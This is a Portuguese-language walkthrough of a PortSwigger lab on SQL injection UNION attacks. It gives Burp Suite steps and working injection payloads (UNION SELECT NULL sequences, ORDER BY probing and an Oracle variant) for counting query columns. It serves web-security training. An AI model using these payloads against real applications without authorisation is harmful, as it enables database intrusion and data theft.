# Lab 03 — SQL injection UNION attack, determining the number of columns returned by the query

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns
**Categoria:** SQL Injection

## Objetivo
Determinar o número de colunas retornadas pela query através de um UNION attack, fazendo a aplicação retornar uma linha adicional contendo valores NULL.

## Vulnerabilidade
O parâmetro `category` é vulnerável a SQL injection. Para um UNION attack funcionar, a query injetada deve retornar o mesmo número de colunas que a query original. O objetivo é descobrir esse número exato.

## Passos para resolver
1. Intercepte no Burp Suite a requisição `GET /filter?category=Gifts`.
2. Envie para o Repeater.
3. Modifique o parâmetro `category` com cada payload abaixo, incrementando os NULLs:
   - `Gifts'+UNION+SELECT+NULL--` → observar se retorna HTTP 200 ou erro
   - `Gifts'+UNION+SELECT+NULL,NULL--` → observar se retorna HTTP 200 ou erro
   - `Gifts'+UNION+SELECT+NULL,NULL,NULL--` → sucesso (200 OK)
4. Quando a quantidade de NULLs corresponde ao número de colunas, a resposta será HTTP 200 com uma linha extra na tabela (com valores vazios/nulos).
5. O lab é resolvido quando a requisição com o número correto de NULLs for enviada com sucesso.

Técnica alternativa com ORDER BY incremental:
```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--   ← erro ocorre aqui se a query tiver 3 colunas
```
Quando o índice excede o número real de colunas, o banco retorna erro. Se ORDER BY 3 funciona mas ORDER BY 4 dá erro, existem 3 colunas.

## Payload
```
' UNION SELECT NULL,NULL,NULL--
```

Progressão de teste:
```
Gifts'+UNION+SELECT+NULL--
Gifts'+UNION+SELECT+NULL,NULL--
Gifts'+UNION+SELECT+NULL,NULL,NULL--
```

Para banco Oracle (exige FROM):
```sql
' UNION SELECT NULL,NULL FROM dual--
```

## Por que funciona
- O UNION permite combinar resultados de duas queries SELECT.
- Ao adicionar NULL por NULL, testamos cada contagem possível de colunas.
- NULL é usado porque é compatível com qualquer tipo de dado, maximizando a chance de sucesso independente dos tipos de colunas.
- Quando o número de NULLs corresponde ao número de colunas da query original, o banco aceita a query e retorna a linha extra com valores nulos.
- Isso estabelece a base para todos os ataques UNION subsequentes.
